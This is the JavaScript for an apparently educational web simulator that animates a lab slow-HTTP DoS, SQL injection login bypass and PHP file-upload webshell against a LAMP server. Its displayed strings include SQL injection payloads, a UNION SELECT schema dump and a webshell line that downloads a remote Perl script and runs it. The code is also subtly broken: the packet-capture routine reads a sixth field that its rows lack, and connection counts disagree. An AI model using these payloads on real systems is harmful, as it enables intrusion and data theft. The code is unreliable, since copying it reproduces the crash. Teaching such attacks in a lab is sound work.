'use strict';

const sleep = ms => new Promise(r => setTimeout(r, ms));
const $ = id => document.getElementById(id);

let setupDone = 0; const SETUP_TOTAL = 6;
let dosRunning = false; let captureRunning = false;
let packetCount = 0; let connCount = 0;
const MAX_CONN = 50;

function updateClock() { const el = $('footerTime'); if (el) el.textContent = new Date().toLocaleTimeString(); }
setInterval(updateClock, 1000); updateClock();

document.querySelectorAll('.tab-btn').forEach(btn => {
  btn.addEventListener('click', () => {
    document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
    document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));
    btn.classList.add('active');
    $('tab-' + btn.dataset.tab).classList.add('active');
  });
});

function animatePacket(type) {
  const lane = $('packetsContainer'); if (!lane) return;
  const dot = document.createElement('div'); dot.className = 'packet-dot ' + type; dot.style.left = '0px'; lane.appendChild(dot);
  const w = lane.offsetWidth - 14; let pos = 0;
  const iv = setInterval(() => { pos += 5; dot.style.left = pos + 'px'; if (pos >= w) { clearInterval(iv); dot.remove(); } }, 20);
  packetCount++; const s = $('statPackets'); if (s) s.textContent = packetCount;
}

function setStatus(text, cls) {
  const dot = document.querySelector('.status-dot'); const tx = $('statusText');
  if (dot) dot.className = 'status-dot ' + cls;
  if (tx) tx.textContent = text;
}

const POPUPS = {
  create_network: { icon: '🌐', title: 'Docker Bridge Network', body: 'Creates an isolated <b>lab_net (10.0.0.0/24)</b> network. The attacker and victim share this private bridge.' },
  launch_victim:  { icon: '🌐', title: 'Victim Web Server', body: 'Ubuntu container at 10.0.0.8 that will run <b>Apache2 + PHP + MySQL</b> — the full LAMP stack targeted by all three attacks.' },
  install_apache: { icon: '⚙️', title: 'LAMP Stack', body: '<b>Apache2</b>: multi-process HTTP server with a limited connection pool (~150). <b>PHP</b>: processes RetrieveFromMySQL.php + uploadfile.php. <b>MySQL</b>: holds Manager_db.' },
  launch_attacker:{ icon: '💀', title: 'Attacker Node', body: 'Ubuntu container at 10.0.0.3 running Python scripts that send malformed HTTP requests and SQL injection payloads to the victim.' },
  copy_scripts:   { icon: '📋', title: 'Attack Scripts', body: '<code>TestHTTPServerWithNoCRLF.py</code>: sends incomplete HTTP. <code>RepeatedAttack.sh</code>: spawns many of these processes. <code>uploadfile.php</code>: the vulnerable upload handler.' },
  setup_db:       { icon: '🗄️', title: 'Manager_db', body: 'Creates <b>Manager_db</b> with an <b>operators</b> table and <b>Operator_view</b>. The SQL injection attack will bypass authentication to dump this view.' },
};

window.closeTeachingPopup = function() { const ov = $('teachingOverlay'); if (ov) ov.style.display = 'none'; };
function showTeachingPopup(key) {
  const p = POPUPS[key]; if (!p) return;
  const ov = $('teachingOverlay'); if (!ov) return;
  ov.innerHTML = `<div class="teaching-popup"><div class="popup-header"><span class="popup-icon">${p.icon}</span><span class="popup-title">${p.title}</span><button class="popup-close" onclick="closeTeachingPopup()">✕ Close</button></div><div class="popup-body">${p.body}</div></div>`;
  ov.style.display = 'flex';
}

function addLine(termId, text, cls = 'out') {
  const body = $(termId); if (!body) return;
  const div = document.createElement('div'); div.className = 'term-line ' + cls; div.innerHTML = text;
  body.appendChild(div); body.scrollTop = body.scrollHeight;
}

const SETUP_OUTPUTS = {
  create_network: [
    { t: 'prompt', l: 'root@host:~# docker network create --subnet=10.0.0.0/24 lab_net' },
    { t: 'success', l: '✓ Network lab_net created (10.0.0.0/24)' },
  ],
  launch_victim: [
    { t: 'prompt', l: 'root@host:~# docker run --name victim_node --network lab_net --ip 10.0.0.8 ubuntu:latest bash' },
    { t: 'success', l: '✓ victim_node started at 10.0.0.8' },
  ],
  install_apache: [
    { t: 'prompt', l: 'root@victim_node:~# apt install -y apache2 php libapache2-mod-php php-mysql mysql-server' },
    { t: 'out', l: 'Reading package lists... Done' },
    { t: 'out', l: 'Unpacking apache2 (2.4.57) ...' },
    { t: 'out', l: 'Unpacking php8.1 ...' },
    { t: 'out', l: 'Unpacking mysql-server (8.0.36) ...' },
    { t: 'success', l: '✓ LAMP stack installed. Apache2 listening on :80' },
  ],
  launch_attacker: [
    { t: 'prompt', l: 'root@host:~# docker run --name attacker_node --network lab_net --ip 10.0.0.3 ubuntu:latest bash' },
    { t: 'success', l: '✓ attacker_node started at 10.0.0.3' },
    { t: 'success', l: '✓ python3 installed on attacker' },
  ],
  copy_scripts: [
    { t: 'prompt', l: 'root@host:~# docker cp TestHTTPServerWithNoCRLF.py RepeatedAttack.sh attacker_node:/root/' },
    { t: 'success', l: '✓ TestHTTPServerWithNoCRLF.py copied to attacker' },
    { t: 'success', l: '✓ RepeatedAttack.sh copied to attacker' },
    { t: 'prompt', l: 'root@host:~# docker cp uploadfile.php RetrieveFromMySQL.php victim_node:/var/www/html/' },
    { t: 'success', l: '✓ uploadfile.php + RetrieveFromMySQL.php deployed on victim' },
  ],
  setup_db: [
    { t: 'prompt', l: 'root@victim_node:~# mysql -e "CREATE DATABASE Manager_db; ..."' },
    { t: 'out', l: 'Creating database Manager_db ...' },
    { t: 'out', l: 'Creating table operators ...' },
    { t: 'out', l: 'Creating view Operator_view ...' },
    { t: 'success', l: '✓ Manager_db ready with 3 rows in Operator_view' },
    { t: 'success', l: '✓ Lab fully ready for attacks!' },
  ],
};

window.runSetupCmd = async function(btn) {
  const item = btn.closest('.cmd-item'); const key = item.dataset.cmd;
  if (item.classList.contains('done')) return;
  btn.disabled = true; item.classList.add('running');
  showTeachingPopup(key);
  for (const ln of (SETUP_OUTPUTS[key] || [])) {
    await sleep(380 + Math.random() * 200);
    addLine('setupTerminalBody', ln.l, ln.t === 'prompt' ? 'cmd' : ln.t);
    animatePacket('scan');
  }
  item.classList.remove('running'); item.classList.add('done');
  setupDone++;
  const pct = Math.round((setupDone / SETUP_TOTAL) * 100);
  const bar = $('setupProgress'); if (bar) bar.style.width = pct + '%';
  const lbl = $('setupProgressPct'); if (lbl) lbl.textContent = setupDone + ' / ' + SETUP_TOTAL + ' steps';
  if (setupDone === SETUP_TOTAL) {
    setStatus('Lab Ready', 'active');
    $('attackerIndicator').classList.add('on'); $('victimIndicator').classList.add('on');
    $('statPhase').textContent = 'Setup Done';
  }
};

/* ── Connection slot helpers ── */
function buildSlots() {
  const container = $('connSlots'); if (!container) return;
  container.innerHTML = '';
  for (let i = 0; i < MAX_CONN; i++) {
    const div = document.createElement('div'); div.className = 'conn-slot'; div.id = 'slot-' + i;
    container.appendChild(div);
  }
}

function fillSlot(idx) {
  const slot = $('slot-' + idx); if (!slot) return;
  slot.className = connCount >= MAX_CONN - 5 ? 'conn-slot full' : 'conn-slot occupied';
}

/* ── SLOW HTTP DoS ── */
window.runRecon = async function() {
  if (dosRunning) return; dosRunning = true;
  buildSlots();
  const btn = $('btn-recon'); if (btn) btn.disabled = true;
  setStatus('Slow HTTP DoS!', 'attack');
  $('statPhase').textContent = 'DoS Active';
  $('victimCard').classList.add('stressed');
  $('victimIndicator').className = 'node-indicator red';
  $('attackerIndicator').classList.add('busy');

  addLine('reconTerminalBody', 'root@attacker_node:~# bash RepeatedAttack.sh', 'prompt');
  addLine('reconTerminalBody2', 'root@victim_node:~# bash CheckNetstat.sh', 'prompt');
  await sleep(300);
  addLine('reconTerminalBody2', 'current time : ' + Math.floor(Date.now()/1000), 'out');

  let iter = 0;
  const iv = setInterval(async () => {
    if (!dosRunning || connCount >= MAX_CONN) { clearInterval(iv); return; }
    iter++;
    const pid = 1000 + iter * 7;
    addLine('reconTerminalBody', `starting a new process at iteration: ${iter}  [PID ${pid}]`, 'out');
    await sleep(50);
    addLine('reconTerminalBody', `  python3 TestHTTPServerWithNoCRLF.py 10.0.0.8 / &`, 'cmd');
    await sleep(50);
    addLine('reconTerminalBody', `  sent another incomplete request to HTTP server`, 'warn');

    fillSlot(connCount);
    connCount++;
    const pct = Math.round((connCount / MAX_CONN) * 100);
    const m = $('dosMeter'); if (m) m.style.width = pct + '%';
    $('meterPct').textContent = connCount + '/' + MAX_CONN;
    $('statProxy').textContent = connCount + '/100';
    animatePacket('slow');

    // NetStat output
    if (connCount % 5 === 0) {
      addLine('reconTerminalBody2', `tcp socket is still open for seconds: ${connCount * 2}`, 'out');
      addLine('reconTerminalBody2', `tcp  0  0  10.0.0.3:${44000+connCount}  10.0.0.8:80  ESTABLISHED`, 'warn');
    }

    if (connCount >= MAX_CONN) {
      clearInterval(iv);
      addLine('reconTerminalBody', '--- Connection pool FULL ---', 'divider');
      addLine('reconTerminalBody', '✗ New legitimate requests are now REJECTED!', 'error');
      $('statServer').textContent = 'DoS Achieved';
      $('statServer').style.color = '#ef4444';
      const nl = $('netstatLine'); if (nl) nl.textContent = '⚠ All 100 connections occupied by attacker! Server down.';
      nl.style.color = '#ef4444';
      narrate('Slow HTTP DoS successful! Apache connection pool exhausted. Server cannot accept legitimate requests.');
      dosRunning = false;
    }
  }, 400);
};

window.resetRecon = function() {
  dosRunning = false; connCount = 0;
  ['reconTerminalBody', 'reconTerminalBody2'].forEach(id => {
    const el = $(id); if (el) el.innerHTML = '<div class="term-line prompt">root@attacker_node:~# <span class="cursor">█</span></div>';
  });
  const m = $('dosMeter'); if (m) m.style.width = '0%';
  $('meterPct').textContent = '0/100';
  $('statProxy').textContent = '0/100';
  $('statServer').textContent = 'Online'; $('statServer').style.color = '';
  $('victimCard').classList.remove('stressed');
  $('victimIndicator').className = 'node-indicator';
  $('attackerIndicator').className = 'node-indicator';
  const btn = $('btn-recon'); if (btn) btn.disabled = false;
  const nl = $('netstatLine'); if (nl) { nl.textContent = 'run CheckNetstat.sh → monitoring connection states...'; nl.style.color = ''; }
  const cont = $('connSlots'); if (cont) cont.innerHTML = '';
  setStatus('Ready', 'idle'); hideNarration();
};

/* ── SQL INJECTION ── */
window.runVictimServer = async function() {
  const btn = $('btn-start-server'); if (btn) btn.disabled = true;
  const sel = $('sqlPayload'); const payload = sel ? sel.value : 'normal';
  $('statPhase').textContent = 'SQL Attack';
  setStatus('SQL Injecting!', 'attack');

  const configs = {
    normal: {
      url: 'GET /RetrieveFromMySQL.php?user=alice&password=secret123 HTTP/1.1',
      query: 'SELECT * FROM Operator_view WHERE username="alice"',
      result: [
        { t: 'success', l: 'Successful connection with the MySQL database' },
        { t: 'out', l: '<table>' },
        { t: 'out', l: '<tr><td>Alice</td><td>Crane</td><td>2026-09-30</td></tr>' },
        { t: 'out', l: '</table>' },
        { t: 'success', l: '✓ Normal query — 1 row returned for user alice' },
      ],
      color: '#22c55e',
    },
    sqli: {
      url: "GET /RetrieveFromMySQL.php?user=root&password=' OR '1'='1 HTTP/1.1",
      query: "SELECT * FROM Operator_view (auth bypassed — password=' OR '1'='1')",
      result: [
        { t: 'warn', l: 'Successful connection with the MySQL database (root user!)' },
        { t: 'error', l: '⚠ SQL INJECTION SUCCESSFUL — All rows returned!' },
        { t: 'out', l: '<table>' },
        { t: 'out', l: '<tr><td>Alice</td><td>Crane</td><td>2026-09-30</td></tr>' },
        { t: 'out', l: '<tr><td>Bob</td><td>Forklift</td><td>2026-10-15</td></tr>' },
        { t: 'out', l: '<tr><td>Carol</td><td>Excavator</td><td>2026-11-01</td></tr>' },
        { t: 'out', l: '</table>' },
        { t: 'error', l: '✗ 3 rows leaked — attacker sees entire Operator_view!' },
      ],
      color: '#ef4444',
    },
    dump: {
      url: "GET /RetrieveFromMySQL.php?user=root&password=' UNION SELECT table_name,2,3 FROM information_schema.tables-- HTTP/1.1",
      query: "UNION SELECT — dumps information_schema",
      result: [
        { t: 'error', l: '⚠ UNION SELECT injection — schema dump in progress!' },
        { t: 'out', l: 'character_sets | collations | tables | columns | routines ...' },
        { t: 'error', l: '✗ ALL DATABASE TABLES ENUMERATED VIA SQL INJECTION' },
      ],
      color: '#f97316',
    },
  };

  const cfg = configs[payload];
  addLine('term-victim-attack', cfg.url, 'warn');
  await sleep(300);
  animatePacket('sql');
  addLine('term-victim-attack', `SQL: ${cfg.query}`, 'cmd');
  await sleep(300);

  for (const ln of cfg.result) {
    await sleep(280);
    addLine('term-attacker-attack', ln.l, ln.t);
    animatePacket(payload === 'normal' ? 'ping' : 'sql');
  }

  if (payload !== 'normal') {
    narrate('SQL Injection succeeded! Unvalidated user input in PHP PDO opens the door to authentication bypass and data leakage.');
  }
  const cb = $('btn-run-client'); if (cb) cb.disabled = false;
  const rb = $('btn-start-server'); if (rb) rb.disabled = false;
};

window.runAttackerClient = async function() {
  const btn = $('btn-run-client'); if (btn) btn.disabled = true;
  setStatus('PHP Webshell Upload!', 'attack');
  $('statPhase').textContent = 'PHP Exploit';

  const lines = [
    { t: 'warn', l: 'POST /uploadfile.php HTTP/1.1' },
    { t: 'warn', l: 'Content-Type: multipart/form-data; boundary=----FormBoundary' },
    { t: 'out', l: '--- Upload: mypage.html (1.4 KB, type: text/html) ---' },
    { t: 'cmd', l: 'uploadfile.php receives file → passes type/size checks' },
    { t: 'cmd', l: '→ fopen("upload/mypage.php", "w")' },
    { t: 'error', l: '→ fwrite webshell header: <?php passthru("wget https://...emailer_pl; perl emailer_pl"); ?>' },
    { t: 'error', l: '→ system("cat mypage.html >> mypage.php")' },
    { t: 'error', l: '→ ln -s mypage.php mypage.html' },
    { t: 'warn', l: 'Stored in: upload/mypage.php (symlinked from mypage.html)' },
    { t: 'error', l: '✗ Webshell deployed! Next GET /upload/mypage.html executes remote Perl emailer!' },
  ];

  for (const ln of lines) {
    await sleep(350);
    addLine('term-victim-attack', ln.l, ln.t);
    animatePacket('php');
  }
  narrate('PHP file upload exploit successful! The "HTML" file is now a PHP webshell that runs arbitrary commands on the server!');
};

window.resetAttack = function() {
  ['term-victim-attack', 'term-attacker-attack'].forEach(id => {
    const el = $(id); if (!el) return;
    const prompt = id.includes('victim') ? 'tail -f /var/log/apache2/access.log' : 'GET /RetrieveFromMySQL.php?...';
    el.innerHTML = `<div class="term-line prompt">${prompt} <span class="cursor">█</span></div>`;
  });
  const btn = $('btn-start-server'); if (btn) btn.disabled = false;
  const cb = $('btn-run-client'); if (cb) cb.disabled = true;
  setStatus('Ready', 'idle'); hideNarration();
};

/* ── PACKET CAPTURE ── */
window.startCapture = async function() {
  if (captureRunning) return; captureRunning = true;
  const tbody = $('captureTableBody'); if (tbody) tbody.innerHTML = '';
  const rows = [
    ['14:22:01.001','10.0.0.3:48801','10.0.0.8:80','TCP','SYN — Slow HTTP connection attempt'],
    ['14:22:01.005','10.0.0.8:80','10.0.0.3:48801','TCP','SYN-ACK — Apache accepts'],
    ['14:22:01.010','10.0.0.3:48801','10.0.0.8:80','HTTP','GET / HTTP/1.1\\r\\nHost: 10.0.0.8\\r\\n (NO blank line!)'],
    ['14:22:16.010','10.0.0.3:48801','10.0.0.8:80','HTTP','[Connection still open — no CRLF terminator sent]'],
    ['14:22:16.011','10.0.0.3:48810','10.0.0.8:80','TCP','SYN — Another slow connection'],
    ['14:22:45.200','10.0.0.3:49001','10.0.0.8:80','HTTP','GET /RetrieveFromMySQL.php?user=root&password=\' OR \'1\'=\'1'],
    ['14:22:45.210','10.0.0.8:80','10.0.0.3:49001','HTTP','200 OK — All 3 rows returned (SQL injection success!)'],
    ['14:22:50.300','10.0.0.3:49100','10.0.0.8:80','HTTP','POST /uploadfile.php (mypage.html — 1.4 KB)'],
    ['14:22:50.400','10.0.0.8:80','10.0.0.3:49100','HTTP','200 OK — Stored in: upload/mypage.php (WEBSHELL!)'],
    ['14:22:55.500','10.0.0.3:49200','10.0.0.8:80','HTTP','GET /upload/mypage.html → executes passthru(wget emailer_pl)'],
    ['14:22:56.001','10.0.0.8:80','104.21.0.1:443','HTTP','GET https://engineering.purdue.edu/kak/emailer_pl'],
  ];
  for (const r of rows) {
    await sleep(320);
    const tr = document.createElement('tr');
    const isBad = r[5].includes('SQL') || r[5].includes('WEBSHELL') || r[5].includes('passthru');
    const color = isBad ? '#ef4444' : (r[5].includes('SYN-ACK') || r[5].includes('200 OK') ? '#22c55e' : '#94a3b8');
    tr.innerHTML = `<td style="font-family:'JetBrains Mono',monospace;color:#64748b">${r[0]}</td><td style="color:#f97316;font-family:'JetBrains Mono'">${r[1]}</td><td style="color:#64748b">→</td><td style="color:#8b5cf6;font-family:'JetBrains Mono'">${r[2]}</td><td style="color:#06b6d4">${r[3]}</td><td style="color:${color};font-size:0.68rem">${r[5]}</td>`;
    tbody.appendChild(tr);
    animatePacket(isBad ? 'sql' : 'slow');
  }
  captureRunning = false;
};

window.resetCapture = function() {
  captureRunning = false;
  const tbody = $('captureTableBody'); if (tbody) tbody.innerHTML = '<tr class="empty-row"><td colspan="6">No packets captured yet. Launch the attacks on the previous tabs first.</td></tr>';
};

function narrate(msg) {
  const box = $('narrationBox'); if (!box) return;
  box.textContent = '💡 ' + msg; box.style.display = 'flex';
  clearTimeout(narrate._t); narrate._t = setTimeout(hideNarration, 7000);
}
function hideNarration() { const box = $('narrationBox'); if (box) box.style.display = 'none'; }
